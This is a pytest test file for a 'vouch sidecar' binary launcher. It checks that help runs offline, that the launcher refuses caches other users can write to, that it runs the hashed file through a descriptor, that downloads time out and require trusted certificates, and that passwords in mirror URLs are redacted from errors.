@pytest.mark.parametrize("flag", ["--help", "-h", "-help"])
def test_vouch_sidecar_help_prints_the_launcher_help_without_downloading(tmp_path, flag):
    (tmp_path / "empty").mkdir()
    asset = asset_name(platform_tag())
    with _release_server(_release(asset=asset, version=UNPINNED)) as (base, asked):
        env = _env(tmp_path, **{RELEASES_ENV: base, VERSION_ENV: UNPINNED})
        result = _run_vouch(["sidecar", "--did", "did:web:a.example", flag], env)
    assert result.returncode == 0, result.stderr
    assert result.stdout.startswith("usage: vouch sidecar")
    assert f"sidecar-v{UNPINNED}" in result.stdout
    assert NO_DOWNLOAD_ENV in result.stdout
    assert "downloading" not in result.stderr
    assert asked == []
    assert not _cache(tmp_path).exists()


def test_vouch_sidecar_help_works_with_downloading_off(tmp_path):
    (tmp_path / "empty").mkdir()
    result = _run_vouch(["sidecar", "--help"], _env(tmp_path, **{NO_DOWNLOAD_ENV: "1"}))
    assert result.returncode == 0
    assert result.stdout.startswith("usage: vouch sidecar")


def test_vouch_sidecar_help_after_a_double_dash_goes_to_the_binary(tmp_path):
    (tmp_path / "empty").mkdir()
    env = _env(tmp_path, **{NO_DOWNLOAD_ENV: "1"})
    result = _run_vouch(["sidecar", "--", "--help"], env)
    assert result.returncode == 127
    assert "none was found" in result.stderr


def test_wants_help_stops_at_a_double_dash():
    assert launcher.wants_help(["--help"])
    assert launcher.wants_help(["--did", "did:web:a.example", "-h"])
    assert not launcher.wants_help(["--", "--help"])
    assert not launcher.wants_help(["--did", "did:web:a.example"])
    assert not launcher.wants_help(["--helpful"])


def test_launcher_help_never_touches_the_network(monkeypatch, tmp_path):
    def no_network(*args, **kwargs):
        raise AssertionError("help must not download")

    monkeypatch.setattr(launcher, "_fetch", no_network)
    monkeypatch.setenv("HOME", str(tmp_path / "home"))
    monkeypatch.setenv("PATH", str(tmp_path / "empty"))
    for name in (BINARY_ENV, VERSION_ENV, NO_DOWNLOAD_ENV, "GOBIN", "GOPATH"):
        monkeypatch.delenv(name, raising=False)
    assert launcher.main(["--help"]) == 0


@pytest.mark.skipif(os.name != "posix", reason="POSIX permissions")
def test_a_home_other_users_can_change_holds_no_cache(tmp_path, capsys):
    env = {"PATH": "", "HOME": str(tmp_path / "home"), VERSION_ENV: "9.9.9"}
    _record(_fake(_cache(tmp_path), name="vouch-sidecar-9.9.9"))
    home = tmp_path / "home"
    assert find_binary(env).endswith("vouch-sidecar-9.9.9")
    os.chmod(home, os.stat(home).st_mode | stat.S_IWOTH)
    with pytest.raises(BinaryNotFound):
        find_binary(env)
    assert "can be changed by other users" in capsys.readouterr().err
    with _release_server(_release()) as (base, asked):
        with pytest.raises(DownloadRefused, match="can be changed by other users"):
            download_binary(_download_env(tmp_path, base), **LINUX)


@pytest.mark.skipif(os.name != "posix", reason="exec through a descriptor")
def test_the_cached_binary_run_is_the_file_that_was_hashed(tmp_path, monkeypatch):
    env = {"PATH": "", "HOME": str(tmp_path / "home"), VERSION_ENV: "9.9.9"}
    cached = _record(_fake(_cache(tmp_path), name="vouch-sidecar-9.9.9"))
    monkeypatch.setattr(os, "environ", dict(env))
    original = open(cached, "rb").read()
    real_find = launcher.find_binary

    def find_then_swap(*args, **kwargs):
        # The file at the path is swapped right after the check: what runs
        # is the descriptor the hash was read from, never the path.
        found = real_find(*args, **kwargs)
        os.unlink(found)
        with open(found, "wb") as f:
            f.write(b"#!/bin/sh\necho swapped\n")
        return found

    monkeypatch.setattr(launcher, "find_binary", find_then_swap)
    ran = []

    class Ran(Exception):
        pass

    def run(target, *rest):
        ran.append(target)
        raise Ran()

    monkeypatch.setattr(os, "execve", run)
    monkeypatch.setattr(os, "execv", run)
    monkeypatch.setattr(os, "supports_fd", {os.execve})
    with pytest.raises(Ran):
        launcher.main(["--version"])
    assert len(ran) == 1 and isinstance(ran[0], int)
    assert os.pread(ran[0], len(original) + 1, 0) == original


def test_an_address_that_does_not_answer_is_given_up_soon(monkeypatch):
    """The download host has several addresses, tried one after the other."""
    import socket

    waited = []

    def no_answer(address, timeout=None, source_address=None, **_options):
        waited.append(timeout)
        raise TimeoutError("timed out")

    monkeypatch.setattr(socket, "create_connection", no_answer)
    with pytest.raises(launcher.DownloadRefused, match="could not be downloaded"):
        launcher._fetch("https://example.org/vouch-sidecar", 100, lambda chunk: None)
    assert waited == [launcher._CONNECT_SECONDS]


def test_only_the_first_answer_is_waited_for_so_shortly(monkeypatch):
    """A proxy may need longer to find the way, and so may the download."""
    import socket

    ours, theirs = socket.socketpair()
    monkeypatch.setattr(socket, "create_connection", lambda *_a, **_k: ours)
    with ours, theirs:
        launcher._reach(("example.org", 443), 60)
        assert ours.gettimeout() == 60
    made = launcher._Connection("example.org", timeout=60)
    assert made._create_connection is launcher._reach


def test_a_download_host_needs_a_certificate_this_machine_trusts(tmp_path):
    import http.server
    import ssl
    import threading
    from datetime import datetime, timedelta, timezone

    pytest.importorskip("cryptography")
    from _spiffe_kit import Authority
    from cryptography.hazmat.primitives import serialization as ser

    now = datetime.now(timezone.utc)
    hour = timedelta(hours=1)
    cert, key = Authority(now=now).svid(
        dns=["localhost"], uris=[], not_before=now - hour, not_after=now + hour
    )
    pem = tmp_path / "server.pem"
    pem.write_bytes(
        cert.public_bytes(ser.Encoding.PEM)
        + key.private_bytes(ser.Encoding.PEM, ser.PrivateFormat.PKCS8, ser.NoEncryption())
    )
    server = http.server.HTTPServer(("127.0.0.1", 0), http.server.SimpleHTTPRequestHandler)
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(str(pem))
    server.socket = context.wrap_socket(server.socket, server_side=True)
    server.handle_error = lambda *_: None
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        url = f"https://localhost:{server.server_address[1]}/vouch-sidecar"
        with pytest.raises(launcher.DownloadRefused, match="(?i)certificate"):
            launcher._fetch(url, 100, lambda chunk: None)
    finally:
        server.shutdown()
        server.server_close()


@pytest.mark.parametrize(
    "base",
    [
        "https://agent:made-up-password@mirror.invalid/releases",
        "http://agent:made-up-password@mirror.invalid/releases",
        "https://agent:made-up-password@mirror.invalid/releases?key=made-up-password",
        "https://agent:443made-up-password@localhost:1/releases",
        # A password with a mark in it that ends the name of a host.
        "https://agent:x/made-up-password@mirror.invalid/releases",
        "https://agent:x?made-up-password@mirror.invalid/releases",
        "https://agent:x#made-up-password@mirror.invalid/releases",
        "https:agent:made-up-password@mirror.invalid/releases",
        "https:/agent:made-up-password@mirror.invalid/releases",
        "made-up-password@mirror.invalid/releases",
    ],
)
def test_a_refusal_does_not_repeat_a_password_in_the_address(tmp_path, base):
    with pytest.raises(DownloadRefused) as refused:
        download_binary(_download_env(tmp_path, base), **LINUX)
    said = str(refused.value)
    assert "made-up" not in said and "agent" not in said and "mirror" not in said
    assert "no user name and no password" in said
